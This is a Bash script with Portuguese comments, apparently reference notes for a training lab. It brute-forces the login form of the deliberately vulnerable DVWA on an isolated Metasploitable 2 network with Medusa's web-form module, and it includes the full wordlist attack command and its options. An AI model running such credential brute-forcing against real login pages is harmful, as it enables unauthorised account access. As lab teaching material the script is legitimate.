#!/bin/bash
# =============================================================================
# dvwa_login_module_notes.sh
# -----------------------------------------------------------------------------
# Referência de comandos usados no laboratório de força bruta contra o
# formulário de login do DVWA (Damn Vulnerable Web Application), rodando no
# Metasploitable 2 / DVWA, usando o módulo "web-form" do Medusa.
#
# IMPORTANTE: este script é apenas documentação executável (comentários +
# comandos de referência). Ajuste os IPs, cookies de sessão (PHPSESSID) e o
# token anti-CSRF (user_token) do DVWA antes de rodar, pois o DVWA gera um
# token novo a cada carregamento da página de login.
#
# Ambiente: rede host-only isolada, DVWA com nível de segurança "low".
# =============================================================================

# Variáveis de ambiente (ajuste conforme sua rede host-only)
TARGET_IP="192.168.56.102"          # IP do Metasploitable2 / DVWA na rede host-only
USERLIST="../wordlists/usernames.txt"
PASSLIST="../wordlists/passwords.txt"

# -----------------------------------------------------------------------------
# 1) Descobrir o cookie de sessão válido antes do brute force
#    (o DVWA exige PHPSESSID + user_token válidos para aceitar o POST)
# -----------------------------------------------------------------------------
echo "[*] Passo manual: abrir http://$TARGET_IP/dvwa/login.php no navegador,"
echo "    copiar o valor do cookie PHPSESSID e o campo oculto user_token"
echo "    (visualizar código-fonte da página de login)."

# -----------------------------------------------------------------------------
# 2) Ataque de força bruta com Medusa no módulo web-form
#    Sintaxe geral do módulo web-form do Medusa:
#    FORM:<página>:<dados-post>:<string-de-falha>
# -----------------------------------------------------------------------------
medusa -h "$TARGET_IP" \
  -U "$USERLIST" \
  -P "$PASSLIST" \
  -M web-form \
  -m FORM:'/dvwa/login.php' \
  -m DENY-SIGNAL:'login failed' \
  -m FORM-DATA:'username=&password=&Login=Login&user_token=SEU_TOKEN_AQUI' \
  -T 10 -t 5 \
  -O resultados_dvwa.txt

# Observações:
# -h   : host alvo
# -U/-P: wordlists de usuário e senha
# -M   : módulo web-form (ataque HTTP)
# -m   : parâmetros específicos do módulo (página, assinatura de falha, campos POST)
# -T/-t: paralelismo (hosts e threads simultâneas)
# -O   : arquivo de saída com resultados

# -----------------------------------------------------------------------------
# 3) Validação de acesso bem-sucedido
#    Após identificar uma credencial válida, validar manualmente fazendo
#    login real via navegador para confirmar (evitar falso-positivo).
# -----------------------------------------------------------------------------
echo "[*] Validar credenciais encontradas fazendo login manual no DVWA."
